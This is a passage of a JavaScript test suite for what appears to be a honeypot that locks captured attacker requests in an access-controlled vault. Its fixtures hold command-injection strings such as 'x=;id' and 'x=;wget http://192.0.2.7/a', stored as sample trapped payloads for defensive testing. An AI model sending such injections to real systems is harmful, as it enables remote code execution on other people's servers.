    const { ticket } = await signTicket(vault.sign, { ids: [id], who: OWNER, to: WINDOW }, NOW);
    await look(vault, form("/ticket", { ticket }));
    await Promise.all(vault.jobs);
    assert.match(sent[0].title, /opened without a ticket/);
    assert.doesNotMatch(JSON.stringify(sent), /x=;id/);
    // One that comes a second time.
    const twice = (await giveTicket(env, { ids: [id], who: OWNER }, NOW)).ticket;
    for (const status of [303, 403]) assert.equal((await look(vault, form("/ticket", { ticket: twice }))).status, status);
    await Promise.all(vault.jobs);
    assert.match(sent.at(-1).title, /a used ticket/);
    // One that never got there is told too, once.
    await giveTicket(env, { ids: [id], who: OWNER }, NOW);
    assert.equal(await lostTickets(env, NOW + 1800e3), 0);
    assert.equal(await lostTickets(env, NOW + 3700e3), 1);
    assert.equal(await lostTickets(env, NOW + 3800e3), 0);
    assert.match(sent.at(-1).title, /was not used/);
    // While the dashboard is down nothing is lost.
    vault.env.LABYRINTH_TOLD = { fetch: async () => new Response(null, { status: 500 }) };
    await look(vault, new Request(`${WINDOW}/open`, { headers: { cookie: cookies.header } }));
    await Promise.all(vault.jobs);
    const untold = () => vault.env.LABYRINTH_VAULT_DB.db.prepare("SELECT count(*) AS n FROM opened WHERE told = 0").get().n;
    assert.equal(untold(), 1);
    vault.env.LABYRINTH_TOLD = { fetch: (url, init) => told.fetch(new Request(url, init), env) };
    await tellAgain(vault.env, { now: true });
    assert.equal(untold(), 0);
  } finally {
    globalThis.fetch = real;
  }
  assert.equal((await told.fetch(new Request("https://told/"), env)).status, 400);
});

test("no more than thirty in an hour", async () => {
  const { vault, env } = await setUp();
  const id = await keep(env, "/a?x=;id", { bait: true });
  const { cookies } = await goIn(vault, env, [id]);
  const again = () => look(vault, new Request(`${WINDOW}/open`, { headers: { cookie: cookies.header } }));
  for (let i = 1; i < LIMITS.perHour; i++) assert.equal((await again()).status, 200, String(i));
  assert.equal((await again()).status, 429);
});

test("the dashboard gives a ticket to its owner only, and has no other way to the vault", async () => {
  const { env } = await setUp();
  const id = await keep(env, "/a?x=;id", { bait: true });
  const ctx = (role, form) => ({ base: "/lab", session: { email: OWNER, role }, token: "t", form });
  const page = await (await payloads(null, env, ctx("owner"))).text();
  assert.match(page, /Open the vault/);
  assert.doesNotMatch(await (await payloads(null, env, ctx("analyst"))).text(), /Open the vault/);
  const answer = await payloads(null, env, ctx("owner", new URLSearchParams({ do: "open", id: String(id) })));
  assert.equal(answer.status, 200);
  assert.match(answer.headers.get("content-security-policy"), /form-action 'self' https:\/\/vault\.example\.workers\.dev;/);
  const html = await answer.text();
  const [, ticket] = /name="ticket" value="([^"]+)"/.exec(html);
  const said = await readTicket((await keysMade()).vault.LABYRINTH_VAULT_TICKETS, ticket);
  assert.deepEqual([said.ids, said.who, said.to, said.ends - said.at], [[id], OWNER, WINDOW, 60]);
  assert.equal((await payloads(null, env, ctx("owner", new URLSearchParams({ do: "open", id: "5" })))).status, 404);
  assert.equal(windowOf({ LABYRINTH_VAULT_URL: "http://vault.example", LABYRINTH_VAULT_SIGN: "x" }), "");
  const { mayPress, asksAgain } = await import("../../src/people.js");
  assert.deepEqual([mayPress("owner", "payloads", "open"), mayPress("analyst", "payloads", "open")], [true, false]);
  assert.ok(asksAgain("payloads", new URLSearchParams({ do: "open" })));
});

test("the settings that are shipped keep the two apart", async () => {
  const { readFile } = await import("node:fs/promises");
  const read = (name) => readFile(new URL(`../../${name}`, import.meta.url), "utf8");
  const plain = (text) => text.replace(/^\s*(#|\/\/).*$/gm, "");
  const vault = plain(await read("wrangler.vault.toml"));
  assert.match(vault, /invocation_logs = false/);
  assert.match(vault, /webcrypto_modern_algorithms/);
  assert.doesNotMatch(vault, /routes|custom_domain|LABYRINTH_DB"|LABYRINTH_KV/);
  assert.doesNotMatch(await read("examples/site-wrangler.toml"), /VAULT_SHOW/, "no site can read");
  for (const name of ["wrangler.toml", "examples/site-wrangler.toml", "labyrinth-dashboard/wrangler.jsonc"]) assert.doesNotMatch(plain(await read(name)), /LABYRINTH_VAULT_(DB|SECRET|PAIR|SETUP)/, name);
  // And no file of the dashboard asks for one of them.
  for (const name of ["index.js", "payloads.js", "vault-link.js", "moved.js", "copies.js", "dashboard.js", "settings.js"]) assert.doesNotMatch(await read(`src/${name}`), /LABYRINTH_VAULT_(DB|SECRET|PAIR|SETUP|OWNER_KEY)/, name);
});

// ---- moving in ----------------------------------------------------------------------------

const OLD = "CREATE TABLE requests (id INTEGER PRIMARY KEY, skeleton INTEGER NOT NULL, first INTEGER NOT NULL, last INTEGER NOT NULL, endless INTEGER NOT NULL, size INTEGER NOT NULL, kind TEXT NOT NULL, meta TEXT NOT NULL, head TEXT NOT NULL, body BLOB NOT NULL) STRICT";
test("the older ones are moved in, all of them, and only then can the open ones go", async () => {
  const { vault, env } = await setUp();
  const old = env.LABYRINTH_DB.db;
  old.exec(OLD);
  const put = old.prepare("INSERT INTO requests VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)");
  const day = NOW / 1000 - 5 * 86400;
  const rows = [
    ["command", "POST /goform/x\nhost: shop.example\ncontent-type: text/plain;charset=UTF-8\nuser-agent: curl/8", `x=;wget http://192.0.2.7/a&colour=${MARK}`, true],
    ["guess", "POST /old/signin\nhost: shop.example", `email=jane@mail.example&password=${MARK}`, false],
    ["other", "POST /contact\nhost: corp.example", `note=${MARK}`, true],
    ["hole", "GET /cgi-bin/x\nhost: shop.example", "", true],
    ["other", "POST /odd\nhost: ???", `a=${MARK}`, false],
    ...Array.from({ length: 12 }, (_, i) => ["command", `GET /a?x=;wget+http://192.0.2.7/${i}\nhost: shop.example`, "", true]),
  ];
  rows.forEach(([kind, head, body], i) => put.run(1000 + i, 50 + i, day + i, day + 100 + i, kind === "guess" ? 1 : 0, 10, kind, JSON.stringify({ start: body, odd: [], length: body.length }), head, bytesOf(body)));
  Object.assign(vault.env, { LABYRINTH_OLD_DB: env.LABYRINTH_DB, LABYRINTH_VAULT_MADE_UP: "corp.example" });
  assert.match(await dropOldTable(env), /Not all of them/);
  assert.match(await dropOldTable({ ...env, LABYRINTH_VAULT: undefined }), /in no vault/);
  let runs = 0;
  while ((await vaultNow(env, NOW / 1000)).left && runs++ < 20) await moveSome(vault.env, NOW + runs * 60e3);
  assert.equal(runs, Math.ceil(rows.length / MOVE.perRun));
  const inVault = await vault.raw();
  assert.equal(inVault.length, rows.length);
  const byOld = new Map(env.LABYRINTH_DB.db.prepare("SELECT was, id, first, last, copy FROM payloads").all().map((r) => [r.was, r]));
  rows.forEach(([, head, body, hot], i) => {
    const copy = byOld.get(1000 + i);
    const row = inVault.find((r) => r.id === copy.id);
    assert.deepEqual([row.first, row.last, row.hot], [day + i, day + 100 + i, hot], head);
    assert.equal(row.text, `${head}\n\n${body}`);
    assert.deepEqual([copy.first, copy.last], [day + i, day + 100 + i]);
  });
  assert.doesNotMatch(JSON.stringify([...byOld.values()]).replaceAll("corp.example", ""), new RegExp(MARK));
  // A visit that was recorded with the old number still finds it.
  assert.equal((await readPayloads(env, { ids: [1001] })).length, 1);
  // The same one sent again is no new row.
  const again = await keep(env, "/goform/x", { body: `x=;wget http://192.0.2.7/a&colour=${MARK}`, headers: { "user-agent": "curl/8" }, attack: true });
  assert.equal(again, byOld.get(1000).id);
  // Nothing was taken away by itself.
  assert.equal(old.prepare("SELECT count(*) AS n FROM requests").get().n, rows.length);
  // Not before the vault itself has counted them, and not when it lacks one.
  assert.match(await dropOldTable(env), /has not counted/);
  assert.equal((await vaultNow(env, NOW / 1000)).sure, false);
  const lacks = vault.env.LABYRINTH_VAULT_DB.db;
  const taken = lacks.prepare("SELECT * FROM rows WHERE id = ?").get(byOld.get(1003).id);
  lacks.prepare("DELETE FROM rows WHERE id = ?").run(taken.id);
  assert.match(await moveSome(vault.env, NOW + 3600e3), /^NOT all of them are in the vault: 17 old ones, but 16 counted/);
  assert.match(await dropOldTable(env), /has not counted/);
  lacks.prepare(`INSERT INTO rows (${Object.keys(taken).join()}) VALUES (${Object.keys(taken).map(() => "?").join()})`).run(...Object.values(taken));
  assert.match(await moveSome(vault.env, NOW + 3660e3), /^NOT .* within half an hour$/, "it does not read all of them every minute");
  assert.equal(await moveSome(vault.env, NOW + 7200e3), "all of them are in the vault: 17 old ones, and 17 counted there");
  assert.equal((await vaultNow(env, NOW / 1000)).sure, true);
  // One that comes after the count is not in it.
  put.run(3000, 1, day, day, 0, 10, "command", "{}", "GET /late?x=;id\nhost: shop.example", bytesOf(""));
  assert.match(await dropOldTable(env), /Not all of them/);
  assert.equal(await moveSome(vault.env, NOW + 9100e3), "1 of 1 moved, 1 tried today".replace("1 tried", "18 tried"));
  assert.match(await dropOldTable(env), /has not counted/);
  assert.match(await moveSome(vault.env, NOW + 9160e3), /^all of them are in the vault: 18 old ones, and 18/);
  assert.equal(old.prepare("SELECT count(*) AS n FROM requests").get().n, rows.length + 1);
  assert.equal(await dropOldTable({ ...env, LABYRINTH_VAULT: undefined }), "", "going back a version and forward again changes nothing");
  assert.equal((await vaultNow(env, NOW / 1000)).old, null);
  assert.equal(await dropOldTable(env), "They are gone already.");
});

test("a run of the move takes only as many as it has time for", async () => {
  const { vault, env } = await setUp();
  env.LABYRINTH_DB.db.exec(OLD);
  const put = env.LABYRINTH_DB.db.prepare("INSERT INTO requests VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)");
  for (let i = 0; i < 4; i++) put.run(1000 + i, 5, 1, NOW / 1000, 0, 10, "command", "{}", `POST /a${i}\nhost: shop.example`, bytesOf(`x=;id&y=${"z".repeat(i ? 25000 : 64000)}`));
  Object.assign(vault.env, { LABYRINTH_OLD_DB: env.LABYRINTH_DB, LABYRINTH_VAULT_MADE_UP: "none" });
  assert.equal(await moveSome(vault.env, NOW), "1 of 1 moved, 1 tried today", "a long one goes alone");
  assert.equal(await moveSome(vault.env, NOW), "2 of 2 moved, 3 tried today");
  assert.equal(await moveSome(vault.env, NOW), "1 of 1 moved, 4 tried today");
});

test("nothing is moved while nobody has said which hosts are made up", async () => {
  const { vault, env } = await setUp();
  env.LABYRINTH_DB.db.exec(OLD);
  env.LABYRINTH_DB.db.prepare("INSERT INTO requests VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)").run(1, 5, 1, NOW / 1000, 0, 10, "other", "{}", "POST /contact\nhost: www.corp.example", bytesOf("a=b"));
  vault.env.LABYRINTH_OLD_DB = env.LABYRINTH_DB;
  for (const said of [undefined, "", "  ", "https://corp.example", "corp.example, not a host"]) {
    vault.env.LABYRINTH_VAULT_MADE_UP = said;
    assert.match(await moveSome(vault.env, NOW), /^not started/, String(said));
  }
  assert.equal((await vault.raw()).length, 0);
  vault.env.LABYRINTH_VAULT_MADE_UP = "corp.example";
  assert.match(await moveSome(vault.env, NOW), /^1 of 1 moved/);
  assert.equal((await vault.raw())[0].hot, true);
});

test("one that cannot be moved is tried again later, and keeps the old ones here", async () => {
  const { vault, env } = await setUp();
  const old = env.LABYRINTH_DB.db;
  old.exec(OLD);
  for (const id of [1, 2]) old.prepare("INSERT INTO requests VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)").run(id, 5, 1, NOW / 1000, 0, 10, "command", "{}", `GET /a${id}?x=;id\nhost: shop.example`, bytesOf(""));
  Object.assign(vault.env, { LABYRINTH_OLD_DB: env.LABYRINTH_DB, LABYRINTH_VAULT_MADE_UP: "none" });
  const key = vault.env.LABYRINTH_VAULT_OWNER_KEY;
  vault.env.LABYRINTH_VAULT_OWNER_KEY = "nonsense";
  assert.match(await moveSome(vault.env, NOW), /^0 of 2 moved/);
  assert.match(await moveSome(vault.env, NOW + 60e3), /^some are left/);
  assert.match(await moveSome(vault.env, NOW + 120e3), /^some are left/);
  assert.match(await dropOldTable(env), /Not all of them/);
  vault.env.LABYRINTH_VAULT_OWNER_KEY = key;
  assert.match(await moveSome(vault.env, NOW + 1900e3), /^2 of 2 moved/);
  assert.match(await moveSome(vault.env, NOW + 1960e3), /2 counted there$/);
});

test("the count goes on where it stopped when there are many", async () => {
  const { vault, env } = await setUp();
  const old = env.LABYRINTH_DB.db;
  old.exec(OLD);
  for (let id = 1; id <= 7; id++) old.prepare("INSERT INTO requests VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)").run(id, 5, 1, NOW / 1000, 0, 10, "command", "{}", `GET /a${id}?x=;id\nhost: shop.example`, bytesOf(""));
  Object.assign(vault.env, { LABYRINTH_OLD_DB: env.LABYRINTH_DB, LABYRINTH_VAULT_MADE_UP: "none" });
  const { page, pages, perRun } = MOVE;
  Object.assign(MOVE, { page: 2, pages: 2, perRun: 7 });
  try {
    assert.match(await moveSome(vault.env, NOW), /^7 of 7 moved/);
    assert.match(await moveSome(vault.env, NOW + 60e3), / 4 are counted in the vault so far$/);
    assert.match(await dropOldTable(env), /has not counted/);
    assert.match(await moveSome(vault.env, NOW + 120e3), /7 old ones, and 7 counted there$/);
  } finally {
    Object.assign(MOVE, { page, pages, perRun });
  }
});

test("a setup key that nobody used is worth nothing after an hour", async () => {
  const { vault, env } = await setUp();
  const id = await keep(env, "/a?x=;id", { bait: true });
  // when: seconds after it was made that it is typed in, late: that the passkey is made.
  const make = async (when, late) => {
    const cookies = jar();
    const [first, then] = [NOW + when * 1000, NOW + late * 1000];
    cookies.take(await look(vault, form("/ticket", { ticket: (await giveTicket(env, { ids: [id], who: OWNER }, first)).ticket }), first));
    const page = await (await see(vault, cookies, "/open", first)).text();
    const answer = await look(vault, form("/setup", { token: field(page, "token"), setup: vault.setup }, { cookies }), first);
    if (answer.status !== 303) return "not taken";
    cookies.take(answer);
    const html = await (await see(vault, cookies, "/passkey/new", first)).text();
    return (await look(vault, form("/passkey/new", { token: field(html, "token"), ask: field(html, "ask"), ...authenticator().make(askedIn(html).question) }, { cookies }), then)).status;
  };
  const made = () => vault.env.LABYRINTH_VAULT_DB.db.prepare("SELECT count(*) AS n FROM passkeys").get().n;
  for (const when of [3600, 12 * 3600, 365 * 86400]) assert.equal(await make(when, when), "not taken", String(when));
  assert.equal(await make(-600, -600), "not taken", "one from the future");
  // Typed in just in time, and the passkey a minute too late.
  await make(3550, 3610);
  assert.equal(made(), 0);
  // Writing another time into it needs the key itself.
  const [kind, , hash] = vault.env.LABYRINTH_VAULT_SETUP.split(".");
  const good = vault.env.LABYRINTH_VAULT_SETUP;
  vault.env.LABYRINTH_VAULT_SETUP = `${kind}.${NOW / 1000 + 7200}.${hash}`;
  assert.equal(await make(7200, 7200), "not taken");
  // And one of the kind that had no time.
  vault.env.LABYRINTH_VAULT_SETUP = `${kind}.${hash}`;
  assert.equal(await make(0, 0), "not taken");
  vault.env.LABYRINTH_VAULT_SETUP = good;
  await make(3500, 3590);
  assert.equal(made(), 1);
});

test("fifty locked keys are fifty lines here, one line on the dashboard, and one of the thirty in an hour", async () => {
  const { vault, env } = await setUp();
  vault.env.LABYRINTH_TOLD = { fetch: (url, init) => told.fetch(new Request(url, init), env) };
  const ids = [];
  for (let i = 0; i < 25; i++) ids.push(await keep(env, "/old/login", { body: `email=jane@mail.example&password=${MARK}${i}` }));
  const { answer, cookies, token } = await goIn(vault, env, ids);
  const lines = (what) => vault.env.LABYRINTH_VAULT_DB.db.prepare("SELECT count(*) AS n FROM opened WHERE what = ? AND told = 1").get(what).n;
  const back = await reopen(/readonly>([^<]+)</.exec(await answer.text())[1], vault.saved);
  assert.equal((await look(vault, form("/keys", { token, keys: back }, { cookies }))).status, 303);
  await Promise.all(vault.jobs);
  await tellAgain(vault.env, { now: true });
  assert.deepEqual([lines("key"), lines("hot")], [25, 25]);
  assert.equal((await look(vault, new Request(`${WINDOW}/open`, { headers: { cookie: cookies.header } }))).status, 200);
  const changes = env.LABYRINTH_DB.db.prepare("SELECT what FROM changes ORDER BY id").all().map((r) => r.what);
  assert.ok(changes.some((what) => /^asked the vault for the locked keys of 25 payloads/.test(what)), changes.join("; "));
  assert.ok(changes.some((what) => /^made 25 payloads readable/.test(what)));
  assert.ok(changes.length <= 4, changes.join("; "));
});

test("two old ones that differ only in who sent them are both moved, whole", async () => {
  const { vault, env } = await setUp();
  const old = env.LABYRINTH_DB.db;
  old.exec(OLD);
  const heads = ["curl/8", "wget/1", "curl/9"].map((from) => `POST /a?x=;id\nhost: shop.example\nx-forwarded-for: 192.0.2.${from.length}\nuser-agent: ${from}`);
  heads.forEach((head, i) => old.prepare("INSERT INTO requests VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)").run(i + 1, 5, i + 1, NOW / 1000 - i, 0, 10, "command", "{}", head, bytesOf("a=1")));
  Object.assign(vault.env, { LABYRINTH_OLD_DB: env.LABYRINTH_DB, LABYRINTH_VAULT_MADE_UP: "none" });
  assert.match(await moveSome(vault.env, NOW), /^3 of 3 moved/);
  assert.match(await moveSome(vault.env, NOW + 60e3), /3 old ones, and 3 counted there$/);
  assert.deepEqual((await vault.raw()).map((r) => r.head), heads);
  for (const was of [1, 2, 3]) assert.equal((await readPayloads(env, { ids: [was] })).length, 1);
  assert.equal(await dropOldTable(env), "");
});

test("an old payload that ends every run it is in holds up no other, and keeps the old ones here", async () => {
  const { vault, env } = await setUp();
  const old = env.LABYRINTH_DB;
  old.db.exec(OLD);
  for (let id = 1; id <= 9; id++) old.db.prepare("INSERT INTO requests VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)").run(id, 5, id, NOW / 1000, 0, 10, "command", "{}", `GET /a${id}?x=;id\nhost: shop.example`, bytesOf(""));
  // As if the time was up at one of them: the run never goes on from there.
  const bad = new Set([2, 5]);
  // The ninth thing that goes into a copy is the number it had (copies.js).
  const never = () => new Promise(() => {});
  const stops = (text, statement) => ({
    ...statement,
    bind: (...args) => (/^INSERT INTO payloads/.test(text) && bad.has(args[8]) ? { run: never } : stops(text, statement.bind(...args))),
  });
  vault.env.LABYRINTH_OLD_DB = { ...old, prepare: (text) => stops(text, old.prepare(text)), batch: (list) => old.batch(list) };
  vault.env.LABYRINTH_VAULT_MADE_UP = "none";
  let minute = 0;
  const run = () => Promise.race([moveSome(vault.env, NOW + minute++ * 60e3), new Promise((done) => setTimeout(done, 300, "ended"))]);
  const said = [];
  const log = console.log;
  console.log = (...all) => said.push(all.join(" "));
  const runs = [];
  try {
    for (let i = 0; i < 12 && !/old ones/.test(runs.at(-1)); i++) runs.push(await run());
  } finally {
    console.log = log;
  }
  const moved = () => old.db.prepare("SELECT was FROM payloads ORDER BY was").all().map((r) => r.was);
  assert.deepEqual(moved(), [1, 3, 4, 6, 7, 8, 9], runs.join("; "));
  assert.match(runs.at(-1), /^NOT all of them are in the vault: 9 old ones, but 7 counted there$/);
  assert.equal(runs.filter((r) => r === "ended").length, 4, "each one ends two runs and no more");
  for (const id of bad) assert.equal(said.filter((line) => line.includes(`old payload ${id} `)).length, 2);
  assert.doesNotMatch(said.join(), /shop\.example|x=/);
  const state = await vaultNow(env, NOW / 1000);
  assert.deepEqual([state.left, state.stuck, state.sure], [2, 2, false]);
  assert.match(await dropOldTable(env), /Not all of them/);
  const { drawHealth } = await import("../../src/health-page.js");
  const page = drawHealth(env, { doc: { open: [], levels: {}, sites: [] }, runs: new Map([["learn", { good: 1, note: "", error: "" }]]), vault: state, now: NOW / 1000 }, { row: (...all) => all.join("|"), titled: (...all) => all.join("|"), press: () => "BUTTON" });
  assert.match(page, /7 of them are in the vault by now\. 2 could not be moved\./);
  assert.doesNotMatch(page, /BUTTON/);
  // Only too much at once: the run of its own gets it in.
  bad.clear();
  old.db.exec("UPDATE stuck SET tries = 1");
  minute += 60;
  for (let i = 0; i < 3; i++) runs.push(await run());
  assert.match(runs.at(-1), /9 old ones, and 9 counted there$/, runs.join("; "));
  assert.equal(await dropOldTable(env), "");
});

test("the key tools say which Node they need", () => {
  for (const version of ["20.1.0", "24.0.0", "24.16.0", "24.17.9"]) assert.match(oldNode(version), new RegExp(`needs Node 24\\.18 or newer, and you have ${version.replaceAll(".", "\\.")}`));
  for (const version of ["24.18.0", "24.21.3", "25.0.0", "26.1.0"]) assert.equal(oldNode(version), "", version);
});

test("a long key in the address of a trapped visit goes into the vault, and only its length anywhere else", async () => {
  const { vault, env } = await setUp();
  const key = (n) => `${n}f9d2c7ab1e84d0c9f3e6a7b5c2d1e0f`;
  const raw = async () => (await vault.raw()).map((r) => [r.head.split("\n")[0], r.hot]).sort();
  const cold = await keep(env, `/files/${key(4)}/a`);
  const next = await keep(env, `/files/${key(5)}/a`);
  const mail = await keep(env, "/unsubscribe/jane@mail.example");
  // Whether the vault may open it goes by the same rule as ever.
  const hot = await keep(env, `/files/${key(6)}/a`, { bait: true });
  assert.equal(new Set([cold, next, mail, hot, 0]).size, 5);
  const all = [[`GET /files/${key(4)}/a`, false], [`GET /files/${key(5)}/a`, false], [`GET /files/${key(6)}/a`, true], ["GET /unsubscribe/jane@mail.example", false]];
  assert.deepEqual(await raw(), all);
  const kept = JSON.stringify(env.LABYRINTH_DB.db.prepare("SELECT * FROM payloads").all());
  assert.doesNotMatch(kept, /f9d2c7ab|jane/);
  assert.match(kept, /\/files\/\{32\}\/a/);
  // Two that differ only in the key are one row on the page.
  const rows = await readPayloads(env);
  assert.equal(rows.find((r) => r.id === cold).skeleton, rows.find((r) => r.id === next).skeleton);
  // A plain visit, a file asked for by its contents, one of our own links, and a host that is
  // all made up, where the records have the whole path.
  const sha = "0123456789abcdef".repeat(4);
  for (const path of ["/", "/backup-2024-01-01-website-old/a.zip", `/.git/objects/4f/${sha.slice(0, 38)}`, `/v2/shop/blobs/sha256:${sha}`]) assert.equal(await keep(env, path), 0, path);
  assert.equal(await keep(env, `/files/${key(7)}/a`, { made: true }), 0);
  assert.deepEqual(await raw(), all);
  // Without a vault there is only the copy.
  const { LABYRINTH_VAULT: _, ...bare } = env;
  forgetPayloads();
  assert.ok(await keep(bare, `/files/${key(8)}/b`));
  assert.doesNotMatch(JSON.stringify(env.LABYRINTH_DB.db.prepare("SELECT * FROM payloads").all()), /f9d2c7ab/);
});
